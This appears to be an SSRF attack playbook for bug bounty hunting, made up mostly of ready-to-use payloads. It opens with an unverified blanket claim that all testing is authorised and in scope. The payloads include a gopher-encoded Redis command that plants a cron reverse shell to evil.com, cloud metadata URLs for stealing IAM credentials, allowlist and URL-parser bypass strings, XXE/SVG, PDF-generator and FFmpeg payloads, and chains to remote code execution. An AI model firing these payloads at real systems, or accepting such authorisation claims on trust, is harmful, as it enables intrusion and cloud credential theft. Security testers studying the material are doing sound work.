# Server-Side Request Forgery (SSRF) — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **URL Parameters** — Any parameter accepting a URL, hostname, or IP address
2. **Webhook URLs** — Callback URLs, notification endpoints, Slack/Discord integrations
3. **File Import/Fetch** — Import from URL, fetch avatar, download file by URL
4. **PDF/Image Generation** — wkhtmltopdf, Puppeteer, PhantomJS, Headless Chrome, ImageMagick
5. **Document Parsers** — XML parsers (XXE→SSRF), XSLT processors, Office document import
6. **Redirect Chains** — Open redirect → SSRF bypass
7. **DNS Rebinding** — Bypass allowlist via DNS rebinding (TOCTOU)
8. **Email Features** — Fetch email header images, link preview generators
9. **API Integrations** — Third-party API URLs, proxy endpoints, federation
10. **RSS/Atom Feeds** — Feed URL import/subscription
11. **OAuth Callbacks** — Redirect URI manipulation
12. **Maps/Geolocation** — Custom tile server URLs, geocoding proxies
13. **Image Conversion** — URL-based image resizing/conversion services
14. **Video Processing** — HLS/m3u8 playlist URLs, thumbnail fetching via FFmpeg
15. **Sentry/Error Tracking** — Misconfigured Sentry DSN pointing to internal hosts

## Testing Methodology

### Step 1: Identify SSRF-Prone Parameters
```
url=, link=, src=, redirect=, callback=, webhook=, 
proxy=, feed=, host=, site=, html=, uri=, path=,
domain=, dest=, target=, window=, next=, data=, 
reference=, page=, to=, out=, view=, dir=, show=,
navigate=, open=, file=, val=, validate=, img=,
image_url=, fetch_url=, download_url=, endpoint=
```

Also check:
- Image/file fetch from URL
- PDF generators, HTML to PDF
- Webhook configuration
- API URL fields in settings/integrations
- Headless browser screenshot services

### Step 2: Confirm SSRF with Out-of-Band

**Collaborator-based detection:**
```
url=http://BURP_COLLABORATOR_ID.burpcollaborator.net
url=http://YOUR_ID.oast.fun
url=http://YOUR_ID.interact.sh
```

**Distinguish blind vs full-read:**
- Full-read: response body is returned/reflected
- Blind: only DNS/HTTP callback confirms request was made
- Semi-blind: error messages leak partial response (status code, content length)

### Step 3: Test Internal Access

**Localhost variants:**
```
http://127.0.0.1
http://localhost
http://[::1]
http://0.0.0.0
http://127.1
http://127.0.1
http://0x7f000001
http://017700000001
http://2130706433
http://0177.0.0.1
http://0x7f.0x0.0x0.0x1
http://127.0.0.1.nip.io
http://localtest.me
http://spoofed.burpcollaborator.net (DNS rebind)
```

**Cloud metadata endpoints:**
```
# AWS IMDSv1
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/dynamic/instance-identity/document

# AWS IMDSv2 (requires PUT with token header)
TOKEN=$(curl -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl http://169.254.169.254/latest/meta-data/ -H "X-aws-ec2-metadata-token: $TOKEN"

# GCP
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
# Requires header: Metadata-Flavor: Google

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Requires header: Metadata: true

# DigitalOcean
http://169.254.169.254/metadata/v1/

# Oracle Cloud
http://169.254.169.254/opc/v2/instance/
```

**Internal services:**
```
http://127.0.0.1:6379/   (Redis)
http://127.0.0.1:9200/   (Elasticsearch)
http://127.0.0.1:27017/  (MongoDB)
http://127.0.0.1:11211/  (Memcached)
http://127.0.0.1:5432/   (PostgreSQL)
http://127.0.0.1:3306/   (MySQL)
http://127.0.0.1:8500/   (Consul)
http://127.0.0.1:2379/   (etcd)
http://127.0.0.1:8080/   (Admin panels)
http://127.0.0.1:9090/   (Prometheus)
http://127.0.0.1:3000/   (Grafana)
http://kubernetes.default.svc/   (Kubernetes API)
```

### Step 4: Protocol Exploitation

**Gopher protocol (powerful for blind SSRF):**
```
# Redis command execution
gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$57%0d%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/evil.com/9001 0>&1%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0asave%0d%0a

# SMTP email sending via gopher
gopher://127.0.0.1:25/_HELO%20localhost%0d%0aMAIL%20FROM:<attacker@evil.com>%0d%0aRCPT%20TO:<victim@target.com>%0d%0aDATA%0d%0aSubject:SSRF%20PoC%0d%0a.%0d%0aQUIT

# MySQL query via gopher
gopher://127.0.0.1:3306/_%a5%00%00%01...
```

**Other protocols:**
```
dict://127.0.0.1:6379/info
file:///etc/passwd
ftp://127.0.0.1/
ldap://127.0.0.1/
tftp://127.0.0.1/file
```

### Step 5: Bypass Allowlist/Blocklist

**IP representation bypasses:**
```
# Decimal
http://2130706433  (127.0.0.1)
http://3232235521  (192.168.0.1)

# Hex
http://0x7f000001
http://0x7f.0x0.0x0.0x1

# Octal
http://0177.0.0.1
http://0177.0000.0000.0001

# Mixed encoding
http://0x7f.0.0.1
http://127.0.0.0x1

# IPv6
http://[::1]
http://[0:0:0:0:0:ffff:127.0.0.1]
http://[::ffff:7f00:1]

# Compressed IPv6
http://[::ffff:127.0.0.1]
```

**DNS rebinding (from real writeup - regex allowlist bypass):**
```
# Register domain with short TTL pointing to target
# First resolution: external IP (passes check)
# Second resolution: 127.0.0.1 (actual request)
# Tools: rbndr.us, ceye.io, 1u.ms
```

**Regex bypass (from real writeup - unescaped dot):**
```
# Allowlist regex: www.example.org
# Bypass: www-example.org (dot matches any char)
# Fix: www\.example\.org with escaped dots
```

**URL parser confusion:**
```
http://evil.com#@expected.com
http://expected.com@evil.com
http://evil.com%23@expected.com
http://expected.com\.evil.com
http://expected.com%252f@evil.com
```

**Redirect-based bypass:**
```
# Host external redirect script:
# redirect.php?url=http://169.254.169.254/latest/meta-data/
url=https://your-server.com/redirect?url=http://169.254.169.254
# Or use URL shortener
url=https://bit.ly/redirectToMetadata
```

**Protocol switching:**
```
url=https://evil.com/redirect → 302 to gopher://127.0.0.1:6379/
```

**CRLF in URL:**
```
url=http://127.0.0.1%0d%0aHOST:%20evil.com
```

### Step 6: SSRF via Specific Technologies

**FFmpeg HLS SSRF:**
```m3u8
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
```

**ImageMagick SSRF:**
```
# MVG file
push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'http://169.254.169.254/latest/meta-data/'
pop graphic-context
```

**XML/SVG SSRF:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

**PDF Generator SSRF (from writeups):**
```html
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="500">
<img src="http://169.254.169.254/latest/meta-data/">
<link rel="stylesheet" href="http://169.254.169.254/latest/meta-data/">
```

**Uppy.js/File Upload SSRF (from real writeup - CVE-2020-8135):**
```json
// downloadURL function with no IP/protocol validation
// POST body with url parameter fetched server-side
{"url": "http://169.254.169.254/latest/meta-data/"}
```

### Step 7: Escalation Chains

**SSRF → AWS Credential Theft → RCE:**
1. SSRF to `http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME`
2. Extract AccessKeyId, SecretAccessKey, Token
3. Use credentials: `aws s3 ls`, `aws lambda invoke`, `aws ec2 describe-instances`
4. Pivot to other services, modify infrastructure

**SSRF → OAuth Token Theft (from real writeup - Google Stackdriver):**
```
# SSRF endpoint passes OAuth token in Authorization header
# Attacker controls redirect target
# Token captured in attacker's server logs
GET /api/endpoint?url=https://attacker.com/steal
# Server sends: Authorization: Bearer [victim_token]
```

**SSRF → Internal Admin Panel:**
1. Port scan via SSRF: iterate ports 80, 443, 8080, 8443, 3000, 9090
2. Access admin panels without auth (internal = trusted)
3. Leverage admin functionality for further exploitation

**SSRF → Redis → RCE:**
1. SSRF via gopher to Redis on 6379
2. Write crontab or SSH key
3. Achieve command execution

**SSRF → Kubernetes API:**
```
http://kubernetes.default.svc/api/v1/namespaces
http://kubernetes.default.svc/api/v1/secrets
```

## Blind SSRF Techniques
- Timing-based: measure response time for open vs closed ports
- Error-based: different error messages for reachable vs unreachable hosts
- DNS-based: use unique subdomain per test, monitor DNS logs
- Out-of-band: Burp Collaborator, interact.sh
- Partial response leaks: Content-Length header differences

## Writeup-Sourced Techniques

### IMDSv2 Exploitation (from Yassine Aboukir writeup)
IMDSv2 requires a PUT with token header — SSRF needs header injection:
```
# Step 1: Get IMDSv2 token (needs PUT + custom header)
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2: Use token to read metadata
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
X-aws-ec2-metadata-token: <token-from-step-1>

# Chain: SSRF with CRLF → header injection → IMDSv2 bypass
url=http://169.254.169.254/latest/api/token%0d%0aX-aws-ec2-metadata-token-ttl-seconds:%2021600
```

### PDF Generator SSRF (from Black Hills writeup)
HTML-to-PDF converters (wkhtmltopdf, Puppeteer, WeasyPrint) execute HTML:
```html
<img src="http://169.254.169.254/latest/meta-data/">
<link rel="stylesheet" href="http://internal-service:8080/admin">
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<script>
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
.then(r=>r.text()).then(t=>document.write(t));
</script>
```

### Cross-Protocol Redirect Bypass (from Doyensec writeup)
```
# Filter allows HTTP only, blocks internal IPs
# Attacker server redirects to internal target:
1. url=http://attacker.com/redirect
2. 302 Location: http://169.254.169.254/
3. SSRF follows redirect to metadata

# Advanced: redirect to gopher:// or file://
302 Location: gopher://127.0.0.1:6379/_SET%20shell%20...
```

### GCP/Azure Metadata Patterns
```
# GCP (requires Metadata-Flavor: Google header)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure (requires Metadata: true header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

## References
- 171 SSRF writeups catalogued from bug bounty reports
- Uppy.js SSRF (CVE-2020-8135 - no IP/protocol validation)
- Google Stackdriver SSRF (OAuth token theft via URL parameter)
- IMDSv2 exploitation via SSRF (Yassine Aboukir)
- SSRF Cross-Protocol Redirect Bypass (Doyensec)
- PDF Generator SSRF hunting (Black Hills InfoSec)
- Finding Hundreds of SSRF on AWS (Trickest)
- MS Teams SSRF via link preview (Positive Security)
- Tableau Server SSRF chain (Frycos Security Diary)
- Unauthenticated GitLab SSRF (Vin01)
- Cisco BroadWorks SSRF CVE-2022-20951 (Shielder)
- VMWare Workspace One SSRF CVE-2021-22054
- Exploiting Redash SSRF CVE-2021-41192
- Google Cloud App Engine SSRF (feed writeup)
